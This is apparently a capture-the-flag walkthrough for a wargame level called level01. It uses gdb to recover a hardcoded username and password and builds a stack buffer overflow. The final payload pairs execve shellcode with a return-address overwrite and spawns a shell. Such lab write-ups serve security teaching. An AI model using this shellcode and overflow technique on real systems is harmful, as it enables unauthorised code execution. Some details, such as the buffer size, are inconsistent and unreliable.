## Level 1 Walkthrough

when we make a quick test to see the pehavior of the program we see the program take a string from the user by `stdin` .

```text
./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: jkdjdk
verifying username....

nope, incorrect username...
```
after entring to the gdb system and disassembling the main function we can see that the program is calling a function called `verify_user_name` and passing the user input to it. 

```text
(gdb) disassemble main
....
....
0x0804852d <+93>:    call   0x8048464 <verify_user_name>
....
....
```

we check this function by desassembling it 

```assembly
(gdb) disassemble verify_user_name
Dump of assembler code for function verify_user_name:
   0x08048464 <+0>:     push   %ebp
   0x08048465 <+1>:     mov    %esp,%ebp
   0x08048467 <+3>:     push   %edi
   0x08048468 <+4>:     push   %esi
   0x08048469 <+5>:     sub    $0x10,%esp
   0x0804846c <+8>:     movl   $0x8048690,(%esp)
   0x08048473 <+15>:    call   0x8048380 <puts@plt>
   0x08048478 <+20>:    mov    $0x804a040,%edx
   0x0804847d <+25>:    mov    $0x80486a8,%eax
   0x08048482 <+30>:    mov    $0x7,%ecx
   0x08048487 <+35>:    mov    %edx,%esi
   0x08048489 <+37>:    mov    %eax,%edi
   0x0804848b <+39>:    repz cmpsb %es:(%edi),%ds:(%esi)
   0x0804848d <+41>:    seta   %dl
   0x08048490 <+44>:    setb   %al
   0x08048493 <+47>:    mov    %edx,%ecx
   0x08048495 <+49>:    sub    %al,%cl
   0x08048497 <+51>:    mov    %ecx,%eax
   0x08048499 <+53>:    movsbl %al,%eax
   0x0804849c <+56>:    add    $0x10,%esp
   0x0804849f <+59>:    pop    %esi
   0x080484a0 <+60>:    pop    %edi
   0x080484a1 <+61>:    pop    %ebp
   0x080484a2 <+62>:    ret    
End of assembler dump.
```
we find the function compare between the address `0x80486a8`and a variable `0x804a040`.
and when we print the content of the address we find 

```text
(gdb) x/s 0x80486a8
0x80486a8:       "dat_wil"
```
and then we check the second address we find it passed as argument to 
`gets` function in the main that's mean it content the user input. 

```text
(gdb) disas main
...
0x08048521 <+81>:    movl   $0x804a040,(%esp)
0x08048528 <+88>:    call   0x8048370 <fgets@plt>
... 

(gdb) x/s 0x804a040
0x804a040:       "jkdjdk"
```

now we can bypass the username check by entering the correct username `dat_wil` and then we can see the program asking for the password. 

```text
./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....

Enter Password: 
pass
nope, incorrect password...
```

we have another check for the password input we disassemble the main 
and i found the function `verify_user_pass` is called after the user input the password. 

```text
(gdb) disassemble main
...
0x0804853a <+106>:   call   0x804847c <verify_user_pass>
...
```
it has the smae behavior of function `verify_user_name` it compare the user input with a hardcoded string at address `0x80486b0`.

```text
(gdb) x/s 0x80486b0
0x80486b0:       "admin"
```

```assembly
(gdb) disas verify_user_pass
Dump of assembler code for function verify_user_pass:
   0x080484a3 <+0>:     push   %ebp
   0x080484a4 <+1>:     mov    %esp,%ebp
   0x080484a6 <+3>:     push   %edi
   0x080484a7 <+4>:     push   %esi
   0x080484a8 <+5>:     mov    0x8(%ebp),%eax
   0x080484ab <+8>:     mov    %eax,%edx
   0x080484ad <+10>:    mov    $0x80486b0,%eax
   0x080484b2 <+15>:    mov    $0x5,%ecx
   0x080484b7 <+20>:    mov    %edx,%esi
   0x080484b9 <+22>:    mov    %eax,%edi
   0x080484bb <+24>:    repz cmpsb %es:(%edi),%ds:(%esi)
   0x080484bd <+26>:    seta   %dl
   0x080484c0 <+29>:    setb   %al
   0x080484c3 <+32>:    mov    %edx,%ecx
   0x080484c5 <+34>:    sub    %al,%cl
   0x080484c7 <+36>:    mov    %ecx,%eax
   0x080484c9 <+38>:    movsbl %al,%eax
   0x080484cc <+41>:    pop    %esi
   0x080484cd <+42>:    pop    %edi
   0x080484ce <+43>:    pop    %ebp
   0x080484cf <+44>:    ret    
End of assembler dump.
```

now we can bypass the password check by entering the correct password `admin` and then we can see the program giving us the flag. 

```text
./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....
Enter Password: 
admin
nope, incorrect password...
```

when i check the behavior of main i found the program if he successfully verify the username and password it give you this message if there is a flase check to the username or password it return and exit that's mean it will not give us the flag if we enter the correct username and password.

that's mean the vernability is not here .

we make a check into `gets` function i found the first one write into the `0x804a040` that's mean ouside our stack frame and the second one write into a local buffer `0x1c(%esp),%eax` that's mean we can try to do buffer overflow to overwrite the return address of the main function and make it jump to the address of the function that give us the flag.


the buffer can hold 64 bytes :
```text
0x60 - 0x1c = 0x44 = 68 bytes
```

we try to find the offset :

```gdb
(gdb) run
The program being debugged has been started already.
Start it from the beginning? (y or n) y
Starting program: /home/users/level01/level01 
********* ADMIN LOGIN PROMPT *********
Enter Username: dat_wil
verifying username....

Enter Password: 
ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcd
nope, incorrect password...


Program received signal SIGSEGV, Segmentation fault.
0x57565554 in ?? ()
```
that mean the return address is overwritten with `0x57565554`  in our payload is `WVUT`

thats mean the offeset to reach the return address is 80 bytes .

and we can inject a shellcode in the first buffer `username` and make overwrite the return address to point to the shellcode by using the buffer two `password` and get a shell.

## the final payload 

```bash
(python -c "print 'dat_wil' + '\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80' + '\n' + 'Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac' + '\x47\xa0\x04\x08'"; cat) | ./level01

********* ADMIN LOGIN PROMPT *********
Enter Username: verifying username....

Enter Password: 
nope, incorrect password...

whoami
level02
```

now i will explain the payload :

1. `dat_wil` : the correct username to bypass the username check.
2. `\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80` : the shellcode to spawn a shell.
3. `\n` : to send the newline character to the program to indicate the end of the password input.
4. `Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac` : the padding to reach the return address.
5. `\x47\xa0\x04\x08` : the address of the shellcode in little-endian format to overwrite the return address and redirect the execution flow to our shellcode to take this address we like 
it 0x804a040 + 7bytes = 0x804a047.